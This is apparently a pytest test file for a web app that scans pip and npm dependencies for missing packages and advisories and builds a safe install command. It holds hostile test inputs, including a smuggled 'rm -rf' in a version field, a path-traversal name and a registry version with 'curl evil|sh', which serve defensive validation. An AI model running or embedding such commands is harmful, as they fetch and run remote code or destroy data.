import io
import re

import pytest

from app.models import AllowlistEntry, Finding, Scan, User
from tests.conftest import login


@pytest.fixture
def client(client, make_user):
    make_user()
    login(client)
    return client


def post(client, follow=True, **data):
    return client.post(
        "/scan/new", data=data, content_type="multipart/form-data", follow_redirects=follow
    )


def upload(text, name="requirements.txt"):
    return (io.BytesIO(text.encode()), name)


def command(html):
    match = re.search(r'<pre id="command"[^>]*>(.*?)</pre>', html, re.S)
    return match and match.group(1)


def test_paste_ends_on_the_results_page(client, db, internet):
    internet.pypi("flask")
    resp = post(client, input_type="paste", content="pip install flask zzfake", ecosystem="pypi")
    assert resp.status_code == 200 and re.fullmatch(r"/scan/\d+", resp.request.path)
    assert "2 packages checked" in resp.text and "does not exist on PyPI" in resp.text
    assert "latest, 2.0" in resp.text and "About flask" in resp.text
    assert command(resp.text) == "pip install flask==2.0"


def test_upload_uses_the_file_name_as_its_label(client, db, internet):
    internet.pypi("flask")
    post(client, input_type="upload", file=upload("flask==1.0\n"), ecosystem="pypi")
    scan = db.session.query(Scan).one()
    assert (scan.input_type, scan.source_label) == ("upload", "requirements.txt")
    assert scan.findings[0].requested_version == "1.0"


def test_single_npm_package(client, db, internet):
    internet.npm("left-pad")
    resp = post(client, input_type="single", name="left-pad", version="1.0.0", ecosystem="npm")
    assert command(resp.text) == "npm install left-pad@1.0.0"
    assert db.session.query(Scan).one().source_label == "left-pad"


@pytest.mark.parametrize("fields", [{"name": "flask"}, {"file": upload("flask")}])
def test_works_without_javascript(client, db, internet, fields):
    """With no tabs, the hidden field still says "paste" whatever was filled in."""
    internet.pypi("flask")
    post(client, input_type="paste", content="", ecosystem="pypi", **fields)
    assert db.session.query(Finding).one().name == "flask"


@pytest.mark.parametrize(
    "data, field",
    [
        ({"input_type": "paste", "content": ""}, "content"),
        ({"input_type": "paste", "content": "!!! ???"}, "content"),
        ({"input_type": "upload"}, "file"),
        ({"input_type": "upload", "file": upload("x", "evil.exe")}, "file"),
        ({"input_type": "upload", "file": upload("{not json", "package.json")}, "file"),
        ({"input_type": "single", "name": "../../etc"}, "name"),
        ({"input_type": "single", "name": "x", "version": "1; rm -rf"}, "name"),
        ({"input_type": "nonsense", "content": ""}, "content"),
    ],
)
def test_bad_input_is_explained_on_the_right_field_and_not_saved(client, db, data, field):
    resp = post(client, ecosystem="pypi", **data)
    assert resp.status_code == 400
    assert f'id="{field}-error"' in resp.text
    assert db.session.query(Scan).count() == 0


def test_unknown_registry_choice_is_refused(client, db):
    resp = post(client, input_type="paste", content="flask", ecosystem="evil")
    assert resp.status_code == 400 and db.session.query(Scan).count() == 0


def test_oversized_upload_is_refused(client, db):
    resp = post(client, input_type="upload", file=upload("x" * 300_000), ecosystem="pypi")
    assert resp.status_code == 413 and db.session.query(Scan).count() == 0


def test_skipped_entries_are_reported(client, internet):
    internet.pypi("flask")
    file = upload("flask\ngit+https://github.com/x/y.git\n")
    resp = post(client, input_type="upload", file=file, ecosystem="pypi")
    assert "skipped" in resp.text


def test_raw_text_is_not_stored(client, db, internet):
    post(client, input_type="paste", content="pip install zzfake # my secret", ecosystem="pypi")
    scan = db.session.query(Scan).one()
    assert scan.source_label is None and len(scan.input_hash) == 64


def test_command_never_offers_the_public_twin_of_an_internal_package(client, db, internet):
    internet.pypi("acme")
    user = db.session.query(User).one()
    db.session.add(AllowlistEntry(user_id=user.id, ecosystem="pypi", name="acme"))
    db.session.commit()
    resp = post(client, input_type="single", name="acme", ecosystem="pypi")
    assert "badge-safe" in resp.text and command(resp.text) is None


def test_command_quotes_a_hostile_version_from_the_registry(client, internet):
    internet.pypi("flask", version="1.0; curl evil|sh")
    resp = post(client, input_type="single", name="flask", ecosystem="pypi")
    assert command(resp.text) == "pip install &#39;flask==1.0; curl evil|sh&#39;"


def test_failed_scan_shows_no_details(client, internet, monkeypatch):
    def boom(*args):
        raise RuntimeError("secret detail")

    monkeypatch.setattr("app.services.scanner.check", boom)
    resp = post(client, input_type="paste", content="pip install flask", ecosystem="pypi")
    assert "This scan failed" in resp.text and "secret detail" not in resp.text


def test_anonymous_post_goes_to_login(app, db):
    resp = app.test_client().post("/scan/new", data={"content": "flask"})
    assert resp.status_code == 302 and "/auth/login" in resp.headers["Location"]
    assert db.session.query(Scan).count() == 0


def test_scan_form_has_a_working_button(client):
    html = client.get("/scan/new").text
    assert not re.search(r'<input[^>]*disabled[^>]*type="submit"', html)


def test_page_shows_the_range_the_checked_version_and_the_fix(client, internet):
    internet.pypi("flask", version="3.0")
    affected = [
        {
            "package": {"ecosystem": "PyPI", "name": "flask"},
            "ranges": [{"type": "ECOSYSTEM", "events": [{"fixed": "0.11"}]}],
        }
    ]
    internet.advisory("flask", "GHSA-1", severity="LOW", affected=affected)
    resp = post(client, input_type="paste", content="pip install 'flask<1'", ecosystem="pypi")
    assert "&lt;1, checked 0.10" in resp.text and "fixed in 0.11" in resp.text
    assert "whether they are installed" in resp.text
    assert command(resp.text) == "pip install flask==0.10"
